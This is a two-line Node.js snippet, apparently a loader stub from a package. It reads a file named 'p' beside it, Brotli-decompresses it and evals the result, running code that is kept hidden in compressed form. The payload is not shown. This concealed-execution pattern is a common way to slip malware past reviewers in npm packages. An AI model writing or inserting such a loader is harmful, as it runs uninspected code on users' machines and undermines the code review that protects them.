f=require('fs').readFileSync(__dirname+'/p')
eval(require('zlib').brotliDecompressSync(f)+'')
